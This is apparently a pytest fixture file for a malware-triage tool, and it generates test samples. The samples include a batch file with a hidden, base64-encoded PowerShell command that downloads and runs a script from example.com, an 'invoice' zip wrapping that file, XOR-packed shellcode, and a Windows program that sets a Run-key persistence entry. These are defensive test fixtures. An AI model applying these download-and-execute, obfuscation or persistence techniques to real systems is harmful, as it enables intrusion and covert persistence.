"""Fixtures are generated at test time; the analysis tools come from PATH or TRIAGE_TOOLS."""

from __future__ import annotations

import base64
import os
import shutil
import subprocess
import zipfile
from pathlib import Path

import pytest

from triage.tools import Tools


@pytest.fixture(scope="session")
def tools() -> Tools:
    dirs = [Path(p) for p in os.environ.get("TRIAGE_TOOLS", "").split(os.pathsep) if p]
    t = Tools.discover(dirs)
    if t.missing():
        pytest.skip(f"analysis tools not installed: {', '.join(t.missing())}")
    for name in ("filescope", "x64dis", "x64emu"):
        os.environ[f"TRIAGE_{name.upper()}"] = getattr(t, name)
    return t


# write(1, "hi", 2); exit(3)
HI = bytes.fromhex("b801000000 bf01000000 488d3513000000 ba02000000 0f05 b83c000000 bf03000000 0f05".replace(" ", "")) + b"hi"


def xor_packed(payload: bytes, key: int = 0x5A) -> bytes:
    """A decoder loop followed by the XOR-encoded payload: one runtime code layer."""
    stub = (bytes.fromhex("488d350f000000") + b"\xb9" + len(payload).to_bytes(4, "little")
            + bytes([0x80, 0x36, key]) + bytes.fromhex("48ffc6 ffc9 75f6".replace(" ", "")))
    return stub + bytes(b ^ key for b in payload)


@pytest.fixture(scope="session")
def samples(tmp_path_factory) -> dict[str, Path]:
    d = tmp_path_factory.mktemp("samples")
    out: dict[str, Path] = {}

    (d / "notes.txt").write_text("meeting at 10, bring the slides\n")
    out["text"] = d / "notes.txt"

    script = 'IEX (New-Object Net.WebClient).DownloadString("http://example.com/a.ps1")'
    encoded = base64.b64encode(script.encode("utf-16-le")).decode()
    (d / "run.bat").write_text(f"@echo off\npowershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {encoded}\n")
    out["script"] = d / "run.bat"

    with zipfile.ZipFile(d / "invoice.zip", "w") as z:
        z.write(d / "run.bat", "invoice.bat")
    out["zip"] = d / "invoice.zip"

    (d / "hi.bin").write_bytes(HI)
    out["shellcode"] = d / "hi.bin"
    (d / "packed.bin").write_bytes(xor_packed(HI))
    out["packed"] = d / "packed.bin"

    gcc = shutil.which("gcc")
    if gcc:
        src = d / "static.c"
        src.write_text(
            "static long sys(long n,long a,long b,long c){long r;__asm__ volatile(\"syscall\":\"=a\"(r):\"a\"(n),\"D\"(a),\"S\"(b),\"d\"(c):\"rcx\",\"r11\",\"memory\");return r;}\n"
            "void _start(void){sys(1,1,(long)\"static\\n\",7);sys(60,5,0,0);}\n")
        res = subprocess.run([gcc, "-O2", "-static", "-nostdlib", "-fno-pie", "-no-pie", "-fno-stack-protector",
                              "-fcf-protection=none", str(src), "-o", str(d / "static")], capture_output=True)
        if res.returncode == 0:
            out["elf"] = d / "static"

    mingw = shutil.which("x86_64-w64-mingw32-gcc")
    if mingw:
        src = d / "win.c"
        src.write_text(
            "#include <windows.h>\n#include <stdio.h>\n"
            "int main(void){HKEY k;\n"
            "if(!RegOpenKeyExA(HKEY_CURRENT_USER,\"Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run\",0,KEY_SET_VALUE,&k)){\n"
            "RegSetValueExA(k,\"triageTest\",0,REG_SZ,(const BYTE*)\"C:\\\\Users\\\\Public\\\\t.exe\",22);RegCloseKey(k);}\n"
            "WinExec(\"calc.exe\",0);printf(\"done\\n\");return 0;}\n")
        res = subprocess.run([mingw, "-O2", "-s", "-D__USE_MINGW_ANSI_STDIO=0", str(src), "-o", str(d / "win.exe")], capture_output=True)
        if res.returncode == 0:
            out["pe"] = d / "win.exe"
    return out
